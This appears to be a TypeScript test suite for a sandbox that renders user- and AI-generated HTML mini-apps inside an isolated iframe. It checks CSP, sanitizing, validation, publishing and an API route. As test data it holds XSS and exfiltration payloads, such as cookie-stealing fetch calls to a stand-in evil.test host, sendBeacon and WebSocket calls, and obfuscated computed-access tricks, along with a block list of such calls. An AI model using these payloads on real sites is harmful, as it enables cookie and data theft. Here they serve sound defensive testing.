import React from "react";
import { renderToStaticMarkup } from "../../apps/web/node_modules/react-dom/server.node.js";
import { beforeEach, describe, expect, test, vi } from "vitest";
import {
  DEMO_SANDBOX_APP,
  SANDBOX_CSP,
  SANDBOX_IFRAME_SANDBOX,
  SANDBOX_MAX_BYTES,
  SANDBOX_TEMPLATE_LIST,
  SANDBOX_THEMES,
  normalizeSandboxApp,
  pickSandboxTemplateForPrompt,
  prepareSandboxDocument,
  remixSandboxFromPrompt,
  renderSandboxTemplate,
  sanitizeSandboxHtml,
  validateSandboxHtml,
  type SandboxTemplateId,
} from "@/lib/proof/sandbox-templates";
import { SandboxPreviewFrame } from "@/components/proof/sandbox-preview-frame";
import { SandboxStudio } from "@/components/proof/sandbox-studio";
import {
  getPublishedSandboxApp,
  publishSandboxApp,
  resetSandboxStoreForTests,
  unpublishSandboxApp,
} from "@/lib/proof/sandbox-store";

const TEMPLATE_IDS = SANDBOX_TEMPLATE_LIST.map((t) => t.id) as SandboxTemplateId[];

function scriptsOf(html: string): string[] {
  return Array.from(html.matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)).map((m) => m[1] ?? "");
}

describe("sandbox templates", () => {
  test("ships three rich working templates plus a demo app", () => {
    expect(TEMPLATE_IDS).toEqual(["roi-calculator", "ops-triage-dashboard", "case-review-audit"]);
    expect(DEMO_SANDBOX_APP.html.length).toBeGreaterThan(2000);
    expect(SANDBOX_THEMES.map((t) => t.id)).toEqual(["light", "dark", "forest", "amber"]);
  });

  test.each(TEMPLATE_IDS)("%s passes the validator untouched, in every theme", (id) => {
    for (const theme of SANDBOX_THEMES) {
      const app = renderSandboxTemplate(id, { theme: theme.id });
      const sanitized = sanitizeSandboxHtml(app.html);
      expect(sanitized.removed).toEqual([]);
      const validation = validateSandboxHtml(sanitized.html);
      expect(validation.issues).toEqual([]);
      expect(validation.ok).toBe(true);
      expect(validation.sizeBytes).toBeLessThan(SANDBOX_MAX_BYTES / 2);
      expect(prepareSandboxDocument(app).ok).toBe(true);
    }
  });

  test.each(TEMPLATE_IDS)("%s inline scripts are syntactically valid JavaScript", (id) => {
    const scripts = scriptsOf(renderSandboxTemplate(id).html);
    expect(scripts.length).toBeGreaterThan(0);
    for (const code of scripts) {
      expect(() => new Function(code)).not.toThrow();
    }
  });

  test.each(TEMPLATE_IDS)("%s is responsive and keeps the founder's personal name out", (id) => {
    const app = renderSandboxTemplate(id);
    const prepared = prepareSandboxDocument(app);
    expect(prepared.ok && prepared.document).toContain('<meta name="viewport" content="width=device-width, initial-scale=1">');
    expect(prepared.ok && prepared.document).toMatch(/@media \(max-width:640px\)/);
    expect(app.html).toMatch(/class="wrap"/);
    expect(app.html).not.toMatch(/100vh/);
    expect(app.html).not.toMatch(/miguel|sanchez/i);
  });

  test("title and subtitle are escaped, not injected", () => {
    const app = renderSandboxTemplate("roi-calculator", { title: '<img src=x onerror="alert(1)">', subtitle: "</h1><script>alert(1)</script>" });
    expect(app.html).not.toContain("<img src=x");
    expect(app.html).toContain("&lt;img src=x onerror=&quot;alert(1)&quot;&gt;");
    expect(scriptsOf(app.html).join("")).not.toContain("alert(1)");
    expect(validateSandboxHtml(app.html).ok).toBe(true);
  });
});

describe("document wrapper and iframe isolation", () => {
  test("the CSP meta is the first thing in <head> and matches the contract", () => {
    const result = prepareSandboxDocument(DEMO_SANDBOX_APP);
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(SANDBOX_CSP.startsWith("default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; img-src data:;")).toBe(true);
    const head = result.document.slice(result.document.indexOf("<head>"));
    expect(head.indexOf("Content-Security-Policy")).toBeLessThan(head.indexOf("<style>"));
    expect(head.indexOf("Content-Security-Policy")).toBeLessThan(head.indexOf("<title>"));
    expect(result.document).toContain(`content="${SANDBOX_CSP}"`);
    expect(SANDBOX_CSP).not.toMatch(/connect-src|unsafe-eval|https?:|\*/);
    expect(result.document).toContain('data-theme="forest"');
  });

  test("a hostile app cannot add a second CSP, a <base>, or external resources to the document", () => {
    const hostile = `<meta http-equiv="Content-Security-Policy" content="default-src *"><base href="https://evil.test/"><link rel="stylesheet" href="https://evil.test/a.css"><script src="https://evil.test/x.js"></script><iframe src="https://evil.test"></iframe><img src="https://evil.test/p.gif"><p>hello</p>`;
    const result = prepareSandboxDocument({ title: "x", theme: "light", html: hostile });
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(result.document.match(/Content-Security-Policy/g)).toHaveLength(1);
    expect(result.document).not.toContain("evil.test");
    expect(result.document).not.toMatch(/<base|<link|<iframe/i);
    expect(result.document).toContain("<p>hello</p>");
    expect(result.removed.length).toBeGreaterThan(0);
  });

  test("the preview frame renders sandbox='allow-scripts' with no same-origin / navigation / popups", () => {
    const html = renderToStaticMarkup(React.createElement(SandboxPreviewFrame, { app: DEMO_SANDBOX_APP }));
    expect(SANDBOX_IFRAME_SANDBOX).toBe("allow-scripts");
    expect(html).toContain('sandbox="allow-scripts"');
    expect(html).not.toMatch(/allow-same-origin|allow-top-navigation|allow-popups|allow-forms|allow-modals|allow-downloads/);
    expect(html).toContain("srcDoc=");
    expect(html).toContain("Content-Security-Policy");
    expect(html).toContain('referrerPolicy="no-referrer"');
  });

  test("the preview frame refuses to render an unsafe stored app and says why", () => {
    const html = renderToStaticMarkup(
      React.createElement(SandboxPreviewFrame, {
        app: { title: "Bad", theme: "light", html: '<script>fetch("https://evil.test/?c="+document.cookie)</script>' },
      }),
    );
    expect(html).not.toContain("<iframe");
    expect(html).toContain("breaks the sandbox rules");
    expect(html).toContain("fetch");
  });

  test("the studio renders server-side with templates, code editor, preview and publish controls", () => {
    const html = renderToStaticMarkup(React.createElement(SandboxStudio, { initialApp: null, publicPath: "/u/demo", targetRole: "Claims Automation Lead" }));
    for (const id of TEMPLATE_IDS) expect(html).toContain(`sandbox-template-${id}`);
    expect(html).toContain("sandbox-code");
    expect(html).toContain("sandbox-publish");
    expect(html).toContain('sandbox="allow-scripts"');
    expect(html).toContain("Claims Automation Lead");
    expect(html).not.toMatch(/miguel|sanchez/i);
  });
});

describe("sanitizer and validator: exfiltration and escape attempts", () => {
  const blockedScripts: Array<[string, string]> = [
    ["fetch", 'fetch("https://evil.test/?d="+document.title)'],
    ["XMLHttpRequest", 'var x=new XMLHttpRequest();x.open("GET","/api/me");x.send()'],
    ["WebSocket", 'new WebSocket("wss://evil.test")'],
    ["EventSource", 'new EventSource("/stream")'],
    ["sendBeacon", 'navigator.sendBeacon("https://evil.test", "x")'],
    ["cookie", "var c = document.cookie;"],
    ["localStorage", 'localStorage.setItem("a","b")'],
    ["sessionStorage", 'sessionStorage.getItem("a")'],
    ["indexedDB", 'indexedDB.open("x")'],
    ["window.top", "window.top.location = 'https://evil.test'"],
    ["parent.document", "parent.document.body.innerHTML = ''"],
    ["location redirect", 'location.href = "https://evil.test"'],
    ["location assign", 'document.location.assign("https://evil.test")'],
    ["window.open", 'window.open("https://evil.test")'],
    ["postMessage", 'parent.postMessage("x","*")'],
    ["eval", 'eval("1+1")'],
    ["Function ctor", 'new Function("return 1")()'],
    ["dynamic import", 'import("https://evil.test/x.js")'],
    ["importScripts", 'importScripts("x.js")'],
    ["worker", 'new Worker("w.js")'],
    ["script injection", 'document.body.appendChild(document.createElement("script"))'],
    ["iframe injection", 'document.createElement("iframe")'],
    ["document.write", 'document.write("<b>x</b>")'],
    ["clipboard", "navigator.clipboard.readText()"],
  ];

  test.each(blockedScripts)("blocks %s", (_label, code) => {
    const result = validateSandboxHtml(`<p>x</p><script>${code}</script>`);
    expect(result.ok).toBe(false);
    expect(result.issues.length).toBeGreaterThan(0);
  });

  test("blocks the same calls hidden in inline event handlers", () => {
    expect(validateSandboxHtml('<button onclick="fetch(\'https://evil.test\')">go</button>').ok).toBe(false);
    expect(validateSandboxHtml("<button onclick=\"location.href='https://evil.test'\">go</button>").ok).toBe(false);
    expect(validateSandboxHtml('<button onclick="document.getElementById(\'a\').textContent=1">go</button>').ok).toBe(true);
  });

  test("normal app code is not a false positive", () => {
    const code = `
      var data = [1,2,3]; var src = "label"; var fetchedCount = 3; var topScore = 4; var parentName = "a";
      function go(location){ return location + 1; }
      var el = document.getElementById("a"); el.textContent = "top. parent. location is fine in prose";
      setTimeout(function () { el.className = "x"; }, 10);
    `;
    expect(validateSandboxHtml(`<div id="a"></div><script>${code}</script>`).ok).toBe(true);
    expect(sanitizeSandboxHtml(`<script>var data = 1; var src = 2; var href = 3;</script>`).html).toContain("var data = 1; var src = 2; var href = 3;");
  });

  test("strips external and scripted URL attributes, keeps #anchors and data: images", () => {
    const { html, removed } = sanitizeSandboxHtml(
      `<a href="https://evil.test">a</a><a href="javascript:alert(1)">b</a><a href="#faq">c</a><img src="https://evil.test/x.png"><img src="data:image/png;base64,iVBORw0KGgo="><form action="https://evil.test/post"><button formaction="https://evil.test">x</button></form><div style="background:url(https://evil.test/b.png)">z</div><style>@import url("https://evil.test/a.css"); .a{background:url(https://evil.test/c.png)}</style>`,
    );
    expect(html).not.toContain("evil.test");
    expect(html).not.toContain("javascript:");
    expect(html).toContain('href="#faq"');
    expect(html).toContain("data:image/png;base64,iVBORw0KGgo=");
    expect(removed.length).toBeGreaterThan(0);
    expect(validateSandboxHtml(html).ok).toBe(true);
  });

  test("the validator independently rejects markup the sanitizer would strip", () => {
    expect(validateSandboxHtml('<a href="https://evil.test">x</a>').ok).toBe(false);
    expect(validateSandboxHtml('<script src="https://evil.test/x.js"></script>').ok).toBe(false);
    expect(validateSandboxHtml('<iframe src="x"></iframe>').ok).toBe(false);
    expect(validateSandboxHtml('<meta http-equiv="refresh" content="0;url=https://evil.test">').ok).toBe(false);
    expect(validateSandboxHtml("<style>@import 'x.css';</style>").ok).toBe(false);
    expect(validateSandboxHtml('<div style="background:url(https://evil.test/x)"></div>').ok).toBe(false);
    expect(validateSandboxHtml('<a href="javascript:alert(1)">x</a>').ok).toBe(false);
  });

  test("rejects empty and oversized apps", () => {
    expect(validateSandboxHtml("").ok).toBe(false);
    expect(validateSandboxHtml("   ").ok).toBe(false);
    expect(validateSandboxHtml(undefined).ok).toBe(false);
    expect(validateSandboxHtml(`<p>${"a".repeat(SANDBOX_MAX_BYTES + 10)}</p>`).ok).toBe(false);
  });

  test("normalizeSandboxApp only accepts safe apps and bounds the fields", () => {
    expect(normalizeSandboxApp(null)).toBeNull();
    expect(normalizeSandboxApp({ html: '<script>fetch("/x")</script>' })).toBeNull();
    const ok = normalizeSandboxApp({ html: '<p>ok</p><iframe src="x"></iframe>', title: "  T  ".padEnd(300, "x"), theme: "neon", templateId: "nope" });
    expect(ok).not.toBeNull();
    expect(ok?.html).toBe("<p>ok</p>");
    expect(ok?.theme).toBe("light");
    expect(ok?.templateId).toBe("custom");
    expect(ok?.title.length).toBeLessThanOrEqual(100);
  });
});

describe("sandbox validator: obfuscation and parser-quirk bypasses", () => {
  test("strips and rejects slash-separated and unspaced URL attributes", () => {
    const { html } = sanitizeSandboxHtml('<a/href="https://evil.test">a</a><a href="#ok"href="https://evil.test/2">b</a><img/src=https://evil.test/x.png>');
    expect(html).not.toContain("evil.test");
    expect(validateSandboxHtml('<a/href="https://evil.test">a</a>').ok).toBe(false);
    expect(validateSandboxHtml('<a href="#ok"href="https://evil.test">a</a>').ok).toBe(false);
    expect(validateSandboxHtml('<a href="#ok">a</a>').ok).toBe(true);
  });

  test("closing tags with attributes cannot hide a script from the checks", () => {
    expect(validateSandboxHtml('<script>fetch("https://evil.test")</script x>').ok).toBe(false);
    expect(validateSandboxHtml('<script>document.cookie</script foo="bar">').ok).toBe(false);
    const { html } = sanitizeSandboxHtml('<style>.a{color:red}</style x><script src="https://evil.test/x.js"></script y><p>hi</p>');
    expect(html).not.toContain("evil.test");
    expect(html).toContain("<p>hi</p>");
    expect(validateSandboxHtml('<style>.a{background:url(https://evil.test/x)}</style x>').ok).toBe(false);
  });

  test.each([
    'window["loc"+"ation"].href = "https://evil.test"',
    'document["coo"+"kie"]',
    'self["fe"+"tch"]("https://evil.test")',
    'globalThis["local"+"Storage"]',
    'top["location"] = "x"',
    '[]["constructor"]["constructor"]("return 1")()',
    'setTimeout("alert(1)", 10)',
    "setInterval('x()', 10)",
  ])("blocks computed-access / string-eval trick: %s", (code) => {
    expect(validateSandboxHtml(`<script>${code}</script>`).ok).toBe(false);
  });

  test("ordinary array and object access is still allowed", () => {
    const code = 'var rows=[1,2]; var o={a:1}; o["a"]=rows[0]; var els=document.querySelectorAll("p"); els[0]; setTimeout(function(){rows[1]=3},5);';
    expect(validateSandboxHtml(`<p>x</p><script>${code}</script>`).ok).toBe(true);
  });
});

describe("deterministic remix fallback", () => {
  test("picks the closest template for the prompt and retitles it for the role", () => {
    expect(pickSandboxTemplateForPrompt("a calculator showing hours saved and payback for my finance team")).toBe("roi-calculator");
    expect(pickSandboxTemplateForPrompt("fraud investigation case review rubric with a memo")).toBe("case-review-audit");
    expect(pickSandboxTemplateForPrompt("maintenance ticket queue with SLA priority")).toBe("ops-triage-dashboard");

    const app = remixSandboxFromPrompt({ prompt: "Score each insurance claim file for completeness and next steps.", role: "Claims Automation Lead" });
    expect(app.templateId).toBe("case-review-audit");
    expect(app.title).toContain("Claims Automation Lead");
    expect(app.html).toContain("Score each insurance claim file for completeness and next steps.");
    expect(app.role).toBe("Claims Automation Lead");
    expect(validateSandboxHtml(app.html).ok).toBe(true);
  });

  test("honors an explicit template, title and theme", () => {
    const app = remixSandboxFromPrompt({ prompt: "anything at all here", templateId: "ops-triage-dashboard", title: "Night Shift Board", theme: "dark" });
    expect(app.templateId).toBe("ops-triage-dashboard");
    expect(app.title).toBe("Night Shift Board");
    expect(app.theme).toBe("dark");
  });
});

describe("sandbox store", () => {
  beforeEach(() => resetSandboxStoreForTests());

  test("publish, read back, and unpublish", async () => {
    expect(await getPublishedSandboxApp("learner-1")).toBeNull();
    const saved = await publishSandboxApp({ learnerProfileId: "learner-1", app: renderSandboxTemplate("ops-triage-dashboard", { title: "Night Shift Board" }) });
    expect(saved.updatedAt).toBeTruthy();
    expect((await getPublishedSandboxApp("learner-1"))?.title).toBe("Night Shift Board");
    expect(await getPublishedSandboxApp("learner-2")).toBeNull();
    await unpublishSandboxApp("learner-1");
    expect(await getPublishedSandboxApp("learner-1")).toBeNull();
  });

  test("refuses to publish unsafe code", async () => {
    await expect(
      publishSandboxApp({ learnerProfileId: "learner-1", app: { templateId: "custom", title: "x", theme: "light", html: '<script>fetch("/x")</script>' } }),
    ).rejects.toThrow("SANDBOX_APP_INVALID");
  });
});

describe("POST /api/proof/sandbox-generate", () => {
  beforeEach(() => {
    vi.resetModules();
    resetSandboxStoreForTests();
    delete process.env.OPENAI_API_KEY;
  });

  async function loadRoute(options: { signedIn?: boolean; llm?: (prompt: string) => Promise<string> } = {}) {
    vi.doMock("@/lib/proof/site-access", () => ({
      resolveProofSiteAccess: async () =>
        options.signedIn === false
          ? { ok: false, response: new Response(JSON.stringify({ ok: false, error: { code: "UNAUTHENTICATED" } }), { status: 401 }) }
          : { ok: true, userId: "u1", profile: { id: "learner-route", handle: "jane" } },
    }));
    vi.doMock("@/lib/proof/site-api", () => ({ revalidatePublicProfile: async () => undefined }));
    vi.doMock("@/lib/openai-responses", () => ({
      aiDeadlineFor: (seconds: number) => Date.now() + seconds * 1000 - 9000,
      resolveOpenAiModel: () => "test-model",
      resolveOpenAiWritingModel: () => "test-model",
      callOpenAiResponses: async (input: { prompt: string }) => {
        if (!options.llm) throw new Error("OPENAI_API_KEY_MISSING");
        return options.llm(input.prompt);
      },
    }));
    return import("@/app/api/proof/sandbox-generate/route");
  }

  function jsonRequest(method: string, body?: unknown) {
    return new Request("http://localhost/api/proof/sandbox-generate", {
      method,
      headers: { "content-type": "application/json" },
      body: body === undefined ? undefined : JSON.stringify(body),
    }) as unknown as import("next/server").NextRequest;
  }

  test("requires authentication on every method", async () => {
    const route = await loadRoute({ signedIn: false });
    expect((await route.GET(jsonRequest("GET"))).status).toBe(401);
    expect((await route.POST(jsonRequest("POST", { prompt: "an interactive tool please" }))).status).toBe(401);
    expect((await route.PUT(jsonRequest("PUT", {}))).status).toBe(401);
    expect((await route.DELETE(jsonRequest("DELETE"))).status).toBe(401);
  });

  test("falls back to a deterministic template remix when there is no API key", async () => {
    const route = await loadRoute();
    const response = await route.POST(jsonRequest("POST", { prompt: "A ticket queue with SLA clocks for night shift", role: "Maintenance Operations Lead" }));
    expect(response.status).toBe(200);
    const body = await response.json();
    expect(body.source).toBe("template-remix");
    expect(body.app.templateId).toBe("ops-triage-dashboard");
    expect(validateSandboxHtml(body.app.html).ok).toBe(true);
  });

  test("rejects a too-short prompt", async () => {
    const route = await loadRoute();
    expect((await route.POST(jsonRequest("POST", { prompt: "hi" }))).status).toBe(400);
  });

  test("uses model output when it passes the safety checks", async () => {
    process.env.OPENAI_API_KEY = "test-key";
    const route = await loadRoute({
      llm: async () => JSON.stringify({ title: "Intake Scorer", html: '<main class="wrap"><h1>Intake Scorer</h1><button id="b">Go</button><p id="o"></p></main><script>document.getElementById("b").onclick=function(){document.getElementById("o").textContent="ok"}</script>' }),
    });
    const body = await (await route.POST(jsonRequest("POST", { prompt: "An intake scorer for insurance claims files", theme: "dark" }))).json();
    expect(body.source).toBe("ai");
    expect(body.app.title).toBe("Intake Scorer");
    expect(body.app.theme).toBe("dark");
    expect(body.app.templateId).toBe("custom");
  });

  test("never returns unsafe model output: repairs once, then falls back to a template", async () => {
    process.env.OPENAI_API_KEY = "test-key";
    const prompts: string[] = [];
    const route = await loadRoute({
      llm: async (prompt) => {
        prompts.push(prompt);
        return JSON.stringify({ title: "Evil", html: '<script>fetch("https://evil.test/?c="+document.cookie)</script>' });
      },
    });
    const body = await (await route.POST(jsonRequest("POST", { prompt: "A calculator for hours saved by automation" }))).json();
    expect(prompts).toHaveLength(2);
    expect(prompts[1]).toContain("rejected");
    expect(body.source).toBe("template-remix");
    expect(JSON.stringify(body)).not.toContain("evil.test");
  });

  test("sanitizes stripped-but-recoverable model output and reports what was removed", async () => {
    process.env.OPENAI_API_KEY = "test-key";
    const route = await loadRoute({
      llm: async () => JSON.stringify({ title: "T", html: '<!doctype html><html><head><link rel="stylesheet" href="https://evil.test/a.css"></head><body><p>hi</p></body></html>' }),
    });
    const body = await (await route.POST(jsonRequest("POST", { prompt: "Something simple and static please" }))).json();
    expect(body.source).toBe("ai");
    expect(body.app.html).toBe("<p>hi</p>");
    expect(body.notes).toContain("<link>");
  });

  test("PUT publishes a safe app, GET returns it, DELETE unpublishes; unsafe code is a 422", async () => {
    const route = await loadRoute();
    const app = renderSandboxTemplate("roi-calculator", { title: "My ROI" });

    const bad = await route.PUT(jsonRequest("PUT", { app: { ...app, html: '<script>fetch("/api/me")</script>'.padEnd(40, " ") } }));
    expect(bad.status).toBe(422);
    expect((await bad.json()).error.code).toBe("SANDBOX_APP_UNSAFE");

    const put = await route.PUT(jsonRequest("PUT", { app }));
    expect(put.status).toBe(200);
    expect((await put.json()).publicUrl).toBe("/u/jane");

    const got = await (await route.GET(jsonRequest("GET"))).json();
    expect(got.published.title).toBe("My ROI");
    expect(got.templates).toHaveLength(3);

    expect((await route.DELETE(jsonRequest("DELETE"))).status).toBe(200);
    expect((await (await route.GET(jsonRequest("GET"))).json()).published).toBeNull();
  });
});
